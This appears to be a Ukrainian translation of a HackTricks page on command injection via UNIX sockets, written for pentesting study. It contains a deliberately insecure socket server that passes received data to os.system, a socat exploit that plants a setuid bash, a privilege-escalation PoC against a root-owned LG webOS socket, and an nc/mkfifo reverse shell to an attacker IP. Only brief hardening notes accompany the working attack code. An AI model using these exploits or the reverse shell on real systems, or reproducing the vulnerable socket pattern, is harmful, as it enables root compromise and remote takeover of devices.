# <span class="translation-source-anchor" id="socket-command-injection"></span>Ін’єкція команд через сокет

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="socket-binding-example-with-python"></span>Приклад прив’язування сокета за допомогою Python

У наступному прикладі **створюється UNIX-сокет** (`/tmp/socket_test.s`), а все, що **отримується** , **виконується** за допомогою `os.system`. Знаю, що ви навряд чи натрапите на таке в реальних умовах, але мета цього прикладу — показати, як виглядає код із використанням UNIX-сокетів і як обробляти введені дані в найгіршому можливому випадку.

```python:s.py
import socket
import os, os.path
import time
from collections import deque

if os.path.exists("/tmp/socket_test.s"):
  os.remove("/tmp/socket_test.s")

server = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
server.bind("/tmp/socket_test.s")
os.system("chmod o+w /tmp/socket_test.s")
while True:
  server.listen(1)
  conn, addr = server.accept()
  datagram = conn.recv(1024)
  if datagram:
    print(datagram)
    os.system(datagram)
    conn.close()
```

**Запустіть** код за допомогою Python: `python s.py` і **перевірте, як сокет очікує на з’єднання**:

```python
netstat -a -p --unix | grep "socket_test"
(Not all processes could be identified, non-owned process info
 will not be shown, you would have to be root to see it all.)
unix  2      [ ACC ]     STREAM     LISTENING     901181   132748/python        /tmp/socket_test.s
```

**Експлойт**

```python
echo "cp /bin/bash /tmp/bash; chmod +s /tmp/bash; chmod +x /tmp/bash;" | socat - UNIX-CLIENT:/tmp/socket_test.s
```

## <span class="translation-source-anchor" id="case-study-root-owned-unix-socket-signal-triggered-escalation-lg-webos"></span>Розбір випадку: ескалація привілеїв через UNIX-сокет із правами root і запуском за сигналом (LG webOS)

Деякі привілейовані демони надають UNIX-сокет із правами root, який приймає недовірені дані та пов’язує привілейовані дії з ідентифікаторами потоків і сигналами. Якщо протокол дає непривілейованому клієнту змогу впливати на вибір цільового нативного потоку, можна запустити привілейований шлях виконання коду й підвищити привілеї.<sup>[[1]](#references)[[2]](#references)</sup>

В основному описі та повідомленні про вразливість наведено таку послідовність дій.<sup>[[1]](#references)[[2]](#references)</sup>

Спостережуваний сценарій:
- Під’єднатися до сокета з правами root (наприклад, /tmp/remotelogger).
- Створити потік і отримати його нативний ідентифікатор (TID).
- Надіслати TID (у запакованому вигляді) разом із доповненням як запит і отримати підтвердження.
- Надіслати певний сигнал цьому TID, щоб запустити привілейовану поведінку.

Наведений нижче скорочений PoC повторює цю послідовність.<sup>[[1]](#references)[[2]](#references)</sup>
Мінімальний ескіз PoC:

```python
import socket, struct, os, threading, time
# Spawn a thread so we have a TID we can signal
th = threading.Thread(target=time.sleep, args=(600,)); th.start()
tid = th.native_id  # Python >=3.8
s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.connect("/tmp/remotelogger")
s.sendall(struct.pack('<L', tid) + b'A'*0x80)
s.recv(4)  # sync
os.kill(tid, 4)  # deliver SIGILL (example from the case)
```

Щоб отримати root-оболонку, можна скористатися простою комбінацією іменованого каналу та nc.<sup>[[2]](#references)</sup>

```bash
rm -f /tmp/f; mkfifo /tmp/f
cat /tmp/f | /bin/sh -i 2>&1 | nc <ATTACKER-IP> 23231 > /tmp/f
```

Notes:
- Цей клас помилок виникає через довіру до значень, отриманих зі стану непривілейованого клієнта (TID), і їх прив’язування до привілейованих обробників сигналів або логіки.<sup>[[1]](#references)</sup>
- Щоб підвищити захищеність, перевіряйте облікові дані для сокета, валідуйте формат повідомлень і не пов’язуйте привілейовані операції із зовнішніми ідентифікаторами потоків.

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Джейлбрейк webOS заради розваги (просто заради розваги)](https://ut.buglloc.com/2025/01/webos-jailbreak/)
- [2] [Обхід каталогів, обхід автентифікації та повне захоплення пристрою LG WebOS TV (розкриття SSD)](https://ssd-disclosure.com/lg-webos-tv-path-traversal-authentication-bypass-and-full-device-takeover/)

{{#include ../../banners/hacktricks-training.md}}
